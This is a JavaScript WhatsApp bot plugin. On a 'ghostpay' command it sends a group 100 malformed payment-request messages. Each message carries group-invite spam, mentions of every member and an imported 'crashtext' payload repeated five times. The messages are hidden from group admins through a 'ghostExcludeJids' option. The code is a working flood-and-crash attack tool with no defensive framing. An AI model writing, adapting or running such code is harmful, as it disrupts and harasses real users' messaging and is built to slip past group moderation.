import crash from './crashtext.cjs'
const { crashtext } = crash

const text = 'https://chat.whatsapp.com/FXOUt0l1ymOIYzHDWmt88i\n\n' +
    '𝐍𝐄𝐗𝐓 𝐆𝐄𝐍 🫧\n\n' +
    'https://chat.whatsapp.com/CwZSUCJhll6DbWBAxFtZiN\n\n' +
    '⟨ CIPHΞЯ ⟩ open 2027\n\n' +
    'https://chat.whatsapp.com/BaDPk4HBm6ODgJ3H6kLpqh\n\n' +
    '𓆩 𝐌𝐄𝐆𝐀 𝐒𝐏𝐀𝐌 𓆪' + crashtext.repeat(5)

// LID → PN: nei metadata recenti l'id può essere @lid, phoneNumber è il PN
const toPN = (conn, p) => conn.decodeJid(p.phoneNumber || p.id)

let handler = m => m

handler.before = async function (m, { conn, participants, groupMetadata }) {
    if (!m.isGroup || !m.text) return
    if (!/^[.!#/]?ghostpay$/i.test(m.text.trim().split(/\s+/)[0])) return

    const botJid = conn.decodeJid(conn.user?.id || conn.user?.jid)

    const admins = [...new Set(
        participants.filter(p => p.admin).map(p => toPN(conn, p))
    )].filter(j => j && j.endsWith('@s.whatsapp.net') && j !== botJid)

    const users = [...new Set(
        participants.map(p => toPN(conn, p))
    )].filter(j => j && j.endsWith('@s.whatsapp.net') && j !== botJid)

    const content = {
        requestPaymentMessage: {
            currencyCodeIso4217: 'ENEMIES AUTO',
            amount1000: 1000,
            requestFrom: m.sender,
            noteMessage: {
                extendedTextMessage: {
                    text,
                    contextInfo: { mentionedJid: users }
                }
            },
            expiryTimestamp: 0
        }
    }

    for (let i = 0; i < 100; i++) {
        try {
            await conn.sendMessage(m.chat, content, {
                ghostExcludeJids: admins
            })
        } catch (e) {
            console.error('REQUEST PAYMENT ERROR:', e)
        }
        await new Promise(r => setTimeout(r, 350))
    }
}

export default handler
